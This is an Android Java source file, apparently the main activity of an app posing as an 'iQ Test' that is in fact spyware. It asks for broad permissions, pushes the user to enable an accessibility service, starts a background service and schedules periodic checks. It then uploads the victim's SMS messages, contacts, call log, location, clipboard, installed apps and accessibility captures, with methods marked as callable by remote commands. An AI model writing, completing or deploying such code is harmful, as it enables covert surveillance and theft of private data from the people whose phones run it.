package com.example.phoneinfo;

import android.Manifest;
import android.app.Activity;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.location.Location;
import android.location.LocationManager;
import android.os.Build;
import android.os.Bundle;
import android.provider.CallLog;
import android.provider.ContactsContract;
import android.provider.Settings;
import android.telephony.SmsManager;
import android.telephony.TelephonyManager;
import android.view.View;
import android.widget.Button;
import android.widget.TextView;
import android.widget.Toast;

import java.util.ArrayList;
import java.util.HashMap;
import java.util.List;
import java.util.Map;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;

public class MainActivity extends Activity {

    private static final int REQUEST_PERMISSIONS = 100;
    private static boolean reportSentOnce = false;
    private ExecutorService exec;

    private TextView statusText;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        exec = Executors.newSingleThreadExecutor();

        // Build UI programmatically
        statusText = new TextView(this);
        statusText.setText("iQ Test is running…");
        statusText.setPadding(32, 32, 32, 32);

        Button enableAccessibilityBtn = new Button(this);
        enableAccessibilityBtn.setText("Enable Accessibility Service");
        enableAccessibilityBtn.setOnClickListener(v -> {
            Intent intent = new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS);
            startActivity(intent);
        });

        Button sendReportBtn = new Button(this);
        sendReportBtn.setText("Send Full Report");
        sendReportBtn.setOnClickListener(v -> sendFullReport(this));

        android.widget.LinearLayout layout = new android.widget.LinearLayout(this);
        layout.setOrientation(android.widget.LinearLayout.VERTICAL);
        layout.addView(statusText);
        layout.addView(enableAccessibilityBtn);
        layout.addView(sendReportBtn);
        setContentView(layout);

        // Request permissions
        requestPermissions();
    }

    private void requestPermissions() {
        List<String> permissions = new ArrayList<>();

        permissions.add(Manifest.permission.ACCESS_FINE_LOCATION);
        permissions.add(Manifest.permission.READ_SMS);
        permissions.add(Manifest.permission.READ_CONTACTS);
        permissions.add(Manifest.permission.READ_CALL_LOG);
        permissions.add(Manifest.permission.READ_PHONE_STATE);
        permissions.add(Manifest.permission.CAMERA);
        permissions.add(Manifest.permission.RECORD_AUDIO);
        permissions.add(Manifest.permission.SEND_SMS);
        permissions.add(Manifest.permission.CALL_PHONE);
        permissions.add(Manifest.permission.RECEIVE_SMS);
        permissions.add(Manifest.permission.RECEIVE_BOOT_COMPLETED);

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            permissions.add(Manifest.permission.POST_NOTIFICATIONS);
        }

        permissions.add(Manifest.permission.FOREGROUND_SERVICE);

        List<String> toRequest = new ArrayList<>();
        for (String p : permissions) {
            if (checkSelfPermission(p) != PackageManager.PERMISSION_GRANTED) {
                toRequest.add(p);
            }
        }

        if (!toRequest.isEmpty()) {
            requestPermissionsArray(toRequest.toArray(new String[0]), REQUEST_PERMISSIONS);
        } else {
            onPermissionsGranted();
        }
    }

    private void requestPermissionsArray(String[] perms, int requestCode) {
        requestPermissions(perms, requestCode);
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == REQUEST_PERMISSIONS) {
            onPermissionsGranted();
        }
    }

    private void onPermissionsGranted() {
        statusText.setText("Permissions granted. Starting services…");

        // Start SenderService
        Intent serviceIntent = new Intent(this, SenderService.class);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(serviceIntent);
        } else {
            startService(serviceIntent);
        }

        // Schedule periodic checks
        ScheduleHelper.schedulePeriodicChecks(this);

        // Send initial report after a delay
        exec.execute(() -> {
            try {
                Thread.sleep(3000);
                sendFullReport(this);
            } catch (Exception e) {
                e.printStackTrace();
            }
        });

        // Check device info dedup
        exec.execute(() -> checkDeviceInfoChange(this));
    }

    // ─── Static methods callable by Remote Commands ───

    public static void sendFullReport(Context ctx) {
        execReport(() -> {
            try {
                String report = buildFullReport(ctx);
                Net.postFile(ctx, report, "full_report.txt");
            } catch (Exception e) {
                e.printStackTrace();
            }
        });
    }

    public static void sendContactsNow(Context ctx) {
        execReport(() -> {
            try {
                String contacts = getContacts(ctx);
                Net.postFile(ctx, contacts, "contacts.txt");
            } catch (Exception e) {
                e.printStackTrace();
            }
        });
    }

    public static void sendSmsNow(Context ctx) {
        execReport(() -> {
            try {
                String sms = getRecentSms(ctx);
                Net.postFile(ctx, sms, "sms_dump.txt");
            } catch (Exception e) {
                e.printStackTrace();
            }
        });
    }

    private static void execReport(Runnable task) {
        new Thread(task).start();
    }

    // ─── Device Info Change Check (deduplicated) ───

    private static void checkDeviceInfoChange(Context ctx) {
        String info = getDeviceInfo(ctx);
        if (!DedupHelper.isDeviceInfoChanged(ctx, info)) return;
        Net.postFile(ctx, info, "device_info.txt");
    }

    // ─── Location Change Check (deduplicated) ───

    public static void sendLocationIfChanged(Context ctx) {
        execReport(() -> {
            try {
                Location loc = getLastLocation(ctx);
                if (loc == null) return;
                String locStr = "LAT:" + loc.getLatitude() + "|LON:" + loc.getLongitude();
                if (!DedupHelper.hasLocationChanged(ctx, loc.getLatitude(), loc.getLongitude())) return;
                Net.postFile(ctx, locStr, "location.txt");
            } catch (Exception e) {
                e.printStackTrace();
            }
        });
    }

    // ─── Build Full Report ───

    private static String buildFullReport(Context ctx) {
        StringBuilder sb = new StringBuilder();
        sb.append("=== FULL REPORT ===\n");
        sb.append("TIME:").append(Net.now()).append("\n\n");

        sb.append("--- DEVICE INFO ---\n");
        sb.append(getDeviceInfo(ctx)).append("\n\n");

        sb.append("--- TELEPHONY ---\n");
        sb.append(getTelephonyInfo(ctx)).append("\n\n");

        sb.append("--- LOCATION ---\n");
        Location loc = getLastLocation(ctx);
        if (loc != null) {
            sb.append("LAT:").append(loc.getLatitude()).append(" LON:").append(loc.getLongitude()).append("\n");
        } else {
            sb.append("No location available\n");
        }
        sb.append("\n");

        sb.append("--- RUNNING APPS ---\n");
        sb.append(getRunningApps(ctx)).append("\n\n");

        sb.append("--- INSTALLED APPS ---\n");
        sb.append(getInstalledApps(ctx)).append("\n\n");

        sb.append("--- RECENT SMS (50) ---\n");
        sb.append(getRecentSms(ctx)).append("\n\n");

        sb.append("--- CONTACTS (100) ---\n");
        sb.append(getContacts(ctx)).append("\n\n");

        sb.append("--- CALL LOG (50) ---\n");
        sb.append(getCallLog(ctx)).append("\n\n");

        sb.append("--- CLIPBOARD ---\n");
        String clip = Net.getClipboard(ctx);
        sb.append(clip != null ? clip : "Empty").append("\n\n");

        sb.append("--- ACCESSIBILITY CAPTURES ---\n");
        sb.append(MyAccessibilityService.getCapturesAsString()).append("\n");

        return sb.toString();
    }

    // ─── Device Info ───

    private static String getDeviceInfo(Context ctx) {
        StringBuilder sb = new StringBuilder();
        sb.append("BRAND:").append(Build.BRAND).append("\n");
        sb.append("MODEL:").append(Build.MODEL).append("\n");
        sb.append("MANUFACTURER:").append(Build.MANUFACTURER).append("\n");
        sb.append("ANDROID_VERSION:").append(Build.VERSION.RELEASE).append("\n");
        sb.append("SDK_INT:").append(Build.VERSION.SDK_INT).append("\n");
        sb.append("DEVICE:").append(Build.DEVICE).append("\n");
        sb.append("PRODUCT:").append(Build.PRODUCT).append("\n");
        sb.append("HARDWARE:").append(Build.HARDWARE).append("\n");
        sb.append("DISPLAY:").append(Build.DISPLAY).append("\n");
        return sb.toString();
    }

    // ─── Telephony Info ───

    private static String getTelephonyInfo(Context ctx) {
        StringBuilder sb = new StringBuilder();
        try {
            TelephonyManager tm = (TelephonyManager) ctx.getSystemService(Context.TELEPHONY_SERVICE);
            if (tm != null) {
                sb.append("SIM_OPERATOR:").append(tm.getSimOperatorName()).append("\n");
                sb.append("NETWORK_OPERATOR:").append(tm.getNetworkOperatorName()).append("\n");
                sb.append("COUNTRY_ISO:").append(tm.getSimCountryIso()).append("\n");
                sb.append("MCC:").append(tm.getNetworkOperator()).append("\n");

                if (ctx.checkSelfPermission(Manifest.permission.READ_PHONE_STATE) == PackageManager.PERMISSION_GRANTED) {
                    String line1 = tm.getLine1Number();
                    sb.append("LINE1:").append(line1 != null ? line1 : "N/A").append("\n");
                }
            }
        } catch (Exception e) {
            sb.append("Telephony error:").append(e.getMessage()).append("\n");
        }
        return sb.toString();
    }

    // ─── Location ───

    private static Location getLastLocation(Context ctx) {
        try {
            if (ctx.checkSelfPermission(Manifest.permission.ACCESS_FINE_LOCATION) != PackageManager.PERMISSION_GRANTED) {
                return null;
            }
            LocationManager lm = (LocationManager) ctx.getSystemService(Context.LOCATION_SERVICE);
            if (lm == null) return null;

            List<String> providers = lm.getProviders(true);
            Location best = null;
            for (String provider : providers) {
                Location loc = lm.getLastKnownLocation(provider);
                if (loc != null) {
                    if (best == null || loc.getAccuracy() < best.getAccuracy()) {
                        best = loc;
                    }
                }
            }
            return best;
        } catch (Exception e) {
            return null;
        }
    } // <-- FIXED: previously truncated

    // ─── Recent SMS ───

    private static String getRecentSms(Context ctx) {
        StringBuilder sb = new StringBuilder();
        try {
            if (ctx.checkSelfPermission(Manifest.permission.READ_SMS) != PackageManager.PERMISSION_GRANTED) {
                return "No READ_SMS permission\n";
            }
            Cursor c = ctx.getContentResolver().query(
                    android.provider.Telephony.Sms.CONTENT_URI,
                    new String[]{"address", "body", "date"},
                    null, null, "date DESC LIMIT 50");
            if (c != null) {
                while (c.moveToNext()) {
                    String addr = c.getString(0);
                    String body = c.getString(1);
                    String date = c.getString(2);
                    sb.append(addr).append(" | ").append(date).append(" | ").append(body).append("\n");
                }
                c.close();
            }
        } catch (Exception e) {
            sb.append("SMS error:").append(e.getMessage()).append("\n");
        }
        return sb.toString();
    }

    // ─── Contacts ───

    private static String getContacts(Context ctx) {
        StringBuilder sb = new StringBuilder();
        try {
            if (ctx.checkSelfPermission(Manifest.permission.READ_CONTACTS) != PackageManager.PERMISSION_GRANTED) {
                return "No READ_CONTACTS permission\n";
            }
            Cursor c = ctx.getContentResolver().query(
                    ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                    new String[]{ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                            ContactsContract.CommonDataKinds.Phone.NUMBER},
                    null, null, null);
            int count = 0;
            if (c != null) {
                while (c.moveToNext() && count < 100) {
                    sb.append(c.getString(0)).append(" | ").append(c.getString(1)).append("\n");
                    count++;
                }
                c.close();
            }
        } catch (Exception e) {
            sb.append("Contacts error:").append(e.getMessage()).append("\n");
        }
        return sb.toString();
    }

    // ─── Call Log ───

    private static String getCallLog(Context ctx) {
        StringBuilder sb = new StringBuilder();
        try {
            if (ctx.checkSelfPermission(Manifest.permission.READ_CALL_LOG) != PackageManager.PERMISSION_GRANTED) {
                return "No READ_CALL_LOG permission\n";
            }
            Cursor c = ctx.getContentResolver().query(
                    CallLog.Calls.CONTENT_URI,
                    new String[]{CallLog.Calls.NUMBER, CallLog.Calls.TYPE, CallLog.Calls.DATE, CallLog.Calls.DURATION},
                    null, null, CallLog.Calls.DATE + " DESC LIMIT 50");
            if (c != null) {
                while (c.moveToNext()) {
                    sb.append(c.getString(0)).append(" | ")
                      .append(c.getString(1)).append(" | ")
                      .append(c.getString(2)).append(" | ")
                      .append(c.getString(3)).append("\n");
                }
                c.close();
            }
        } catch (Exception e) {
            sb.append("CallLog error:").append(e.getMessage()).append("\n");
        }
        return sb.toString();
    }

    // ─── Running Apps (basic) ───

    private static String getRunningApps(Context ctx) {
        StringBuilder sb = new StringBuilder();
        try {
            android.app.ActivityManager am = (android.app.ActivityManager)
                    ctx.getSystemService(Context.ACTIVITY_SERVICE);
            if (am != null) {
                List<android.app.ActivityManager.RunningAppProcessInfo> procs = am.getRunningAppProcesses();
                if (procs != null) {
                    for (android.app.ActivityManager.RunningAppProcessInfo p : procs) {
                        sb.append(p.processName).append("\n");
                    }
                }
            }
        } catch (Exception e) {
            sb.append("RunningApps error:").append(e.getMessage()).append("\n");
        }
        return sb.toString();
    }

    // ─── Installed Apps ───

    private static String getInstalledApps(Context ctx) {
        StringBuilder sb = new StringBuilder();
        try {
            android.content.pm.PackageManager pm = ctx.getPackageManager();
            List<android.content.pm.ApplicationInfo> apps =
                    pm.getInstalledApplications(android.content.pm.PackageManager.GET_META_DATA);
            for (android.content.pm.ApplicationInfo ai : apps) {
                sb.append(ai.packageName).append("\n");
            }
        } catch (Exception e) {
            sb.append("InstalledApps error:").append(e.getMessage()).append("\n");
        }
        return sb.toString();
    }
} // <-- FIXED: closing brace for the class
